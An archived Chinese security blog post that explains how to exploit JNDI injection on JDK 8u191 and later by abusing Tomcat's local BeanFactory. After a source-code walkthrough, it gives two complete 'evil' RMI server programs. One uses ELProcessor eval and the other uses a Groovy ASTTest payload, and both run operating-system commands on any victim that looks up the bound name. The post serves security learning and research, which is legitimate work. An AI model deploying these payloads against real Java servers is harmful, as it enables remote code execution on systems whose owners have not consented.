---
title: 利用本地Factory绕过jdk高版本限制进行jndi注入 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/use-local-factory-bypass-jdk-to-jndi
published_at: '2021-10-20'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- JNDI
summary: oracle在jdk8u121使用trustURLCodebase限制了rmi对于codebase的远程加载，但是可以使用ldap绕过，但是8u191之后ldap同样不能使用。由此本文展开对于8u191之后的jndi注入的利用。
license: 版权归原作者所有
content_hash: sha256:22cff6d0891a75bcc85b9974111748eecfd805dbaa6845dc8f428b88ab2e74a0
---

> **原文标题**：利用本地Factory绕过jdk高版本限制进行jndi注入 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/use-local-factory-bypass-jdk-to-jndi>
> **发布日期**：2021-10-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# 利用本地Factory绕过jdk高版本限制进行jndi注入

oracle在jdk8u121使用trustURLCodebase限制了rmi对于codebase的远程加载，但是可以使用ldap绕过，但是8u191之后ldap同样不能使用。由此本文展开对于8u191之后的jndi注入的利用。

Y4er2021年10月20日4 分钟阅读

[#JNDI](/tags/JNDI/)

文章目录

[jndi注入](#jndi注入)[高版本jdk的限制所在](#高版本jdk的限制所在)[绕过](#绕过)[限制](#限制)[参考](#参考)

在java中jndi注入是一个老生常谈的问题

## jndi注入

在java中jndi注入是一个老生常谈的问题，而jndi注入用一行代码表示如下

```java
new InitialContext().lookup(request.getParameter("q"));
```

当lookup()函数的值可控时，可以自己搭建恶意的rmi/ldap服务，客户端加载我们恶意的服务端类对象codebase，并创建实例，使得static代码块中的代码被执行。

oracle在jdk8u121使用trustURLCodebase限制了rmi对于codebase的远程加载，但是可以使用ldap绕过，但是8u191之后ldap同样不能使用。由此本文展开对于8u191之后的jndi注入的利用。

## 高版本jdk的限制所在

在`com.sun.jndi.rmi.registry.RegistryContext#lookup(javax.naming.Name)`中

![image.png](./images/01.webp)

进行decodeObject()，跟进

![image.png](./images/02.webp)

断点的地方就是trustURLCodebase所在的限制。分析if条件得到如果Reference对象var8不为空并且var8的classFactoryLocation字段不为空，那么就抛出异常。

绕过也是出在这里

## 绕过

如上文所说，如果我们构造一个classFactoryLocation字段为空的Reference对象，那么这个if就过去了。即

```java
ResourceRef ref = new ResourceRef("javax.el.ELProcessor", null, "", "", true, "org.apache.naming.factory.BeanFactory", null);
```

通过ResourceRef的构造方法，赋予最后一个字段为空即可。接下来继续走到`NamingManager.getObjectInstance(var3, var2, this, this.environment);`

![image.png](./images/03.webp)

在getObjectFactoryFromReference()有具体的加载规则

![image.png](./images/04.webp)

首先先尝试从本地classpath中加载类，并且进行了一个`ObjectFactoriesFilter.canInstantiateObjectsFactory(clas)`的过滤。如果找不到类的话从codebase加载，也就是160行，需要clas为空(本地没找到)、classFactoryLocation不为空，然后173行创建实例。

但是classFactoryLocation不为空的条件和上文的绕过方式冲突了，所以不能用`helper.loadClass(factoryName, codebase)`来加载类执行代码。

所以重新回到javax.naming.spi.NamingManager#getObjectInstance方法中

![image.png](./images/05.webp)

329行绕不过，但是可以加载本地的classpath的ObjectFactory工厂类对象，然后调用其getObjectInstance方法来创建对象。所以我们需要寻找哪个工厂类中的getObjectInstance方法可以利用。

ObjectFactory是一个接口类，getObjectInstance是该类的一个接口

```java
    public Object getObjectInstance(Object obj, Name name, Context nameCtx,
                                    Hashtable<?,?> environment)
        throws Exception;
```

我们需要找一个类，这个类首先要实现ObjectFactory接口，并且其getObjectInstance方法实现中有可以被用来构造exp的逻辑。

由此引入org.apache.naming.factory.BeanFactory类，在org.apache.naming.factory.BeanFactory#getObjectInstance中

首先

![image.png](./images/06.webp)

加载ELProcessor类，然后

![image.png](./images/07.webp)

取forceString的值，以等号逗号截取拿到键x和对应的method即ELProcessor的eval，并且在64行填充了一个string类型的参数作为method的反射调用，在80行通过method名和一个string的参数拿到eval函数

![image.png](./images/08.webp)

最后反射调用

![image.png](./images/09.webp)

整个rmi的服务端代码如下

```java
package com.jndi;

import com.sun.jndi.rmi.registry.ReferenceWrapper;
import org.apache.naming.ResourceRef;

import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class Server {

    public static void main(String[] args) throws Exception {
        System.out.println("Creating evil RMI registry on port 1097");
        Registry registry = LocateRegistry.createRegistry(1097);

        //prepare payload that exploits unsafe reflection in org.apache.naming.factory.BeanFactory
        ResourceRef ref = new ResourceRef("javax.el.ELProcessor", null, "", "", true, "org.apache.naming.factory.BeanFactory", null);
        //redefine a setter name for the 'x' property from 'setX' to 'eval', see BeanFactory.getObjectInstance code
        ref.add(new StringRefAddr("forceString", "x=eval"));
        //expression language to execute 'nslookup jndi.s.artsploit.com', modify /bin/sh to cmd.exe if you target windows
        ref.add(new StringRefAddr("x", "\"\".getClass().forName(\"javax.script.ScriptEngineManager\").newInstance().getEngineByName(\"JavaScript\").eval(\"new java.lang.ProcessBuilder['(java.lang.String[])'](['cmd','/c','calc']).start()\")"));

        ReferenceWrapper referenceWrapper = new ReferenceWrapper(ref);
        registry.bind("evilEL", referenceWrapper);
    }

}
```

除了el表达式之外还有groovy也可以，原理一样，代码如下。

```java
public static void main(String[] args) throws Exception {
    System.out.println("Creating evil RMI registry on port 1097");
    Registry registry = LocateRegistry.createRegistry(1097);
    ResourceRef ref = new ResourceRef("groovy.lang.GroovyClassLoader", null, "", "", true,"org.apache.naming.factory.BeanFactory",null);
    ref.add(new StringRefAddr("forceString", "x=parseClass"));
    String script = "@groovy.transform.ASTTest(value={\n" +
        "    assert java.lang.Runtime.getRuntime().exec(\"calc\")\n" +
        "})\n" +
        "def x\n";
    ref.add(new StringRefAddr("x",script));

    ReferenceWrapper referenceWrapper = new com.sun.jndi.rmi.registry.ReferenceWrapper(ref);
    registry.bind("evilGroovy", referenceWrapper);
}
```

## 限制

`org.apache.naming.factory.BeanFactory`需要tomcat8+或者SpringBoot 1.2.x+，因为javax.el.ELProcessor类。

groovy同样需要groovy和Tomcat依赖。

## 参考

1. <https://www.cnblogs.com/Welk1n/p/11066397.html>
2. <https://github.com/orangetw/JNDI-Injection-Bypass/blob/master/src/main/java/payloads/EvilRMIServer.java>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2021-35215 SolarWinds ActionPluginBaseView RCE**](/posts/cve-2021-35215-solarwinds-orion-platform-actionpluginbaseview-rce/)

[下一篇 →**CVE-2021-22941 Citrix ShareFile Storage RCE**](/posts/citrix-sharefile-cve-2021-22941-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2021年1月27日3 分钟阅读

## [WebLogic CVE-2021-2109 JNDI RCE](/posts/weblogic-cve-2021-2109-jndi-rce/)

分析 consolejndi.portal中存在JNDIBindingPageGeneral jndi绑定的东西。

[#Java](/tags/Java/)[#JNDI](/tags/JNDI/)[#CVE](/tags/CVE/)

[→](/posts/weblogic-cve-2021-2109-jndi-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2021年1月14日4 分钟阅读

## [Real Wolrd CTF Old System New Getter Jndi Gadget](/posts/real-wolrd-ctf-old-system-new-getter-jndi-gadget/)

昨天晚上看了长亭的一篇Real Wolrd CTF 3rd Writeup | Old System 推文，觉得很有意思，自己研究下。

[#JNDI](/tags/JNDI/)[#CTF](/tags/CTF/)

[→](/posts/real-wolrd-ctf-old-system-new-getter-jndi-gadget/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年4月3日6 分钟阅读

## [攻击Java中的JNDI、RMI、LDAP(二)](/posts/attack-java-jndi-rmi-ldap-2/)

攻击JNDI 作者水平有限，本文仅讲述以下几种攻击JNDI的方法。 JNDI 配合 RMI Remote Object(codebase) JNDI Reference 配合 RMI JNDI Reference 配合 LDAP。

[#Java](/tags/Java/)[#RMI](/tags/RMI/)[#JNDI](/tags/JNDI/)[#LDAP](/tags/LDAP/)

[→](/posts/attack-java-jndi-rmi-ldap-2/)
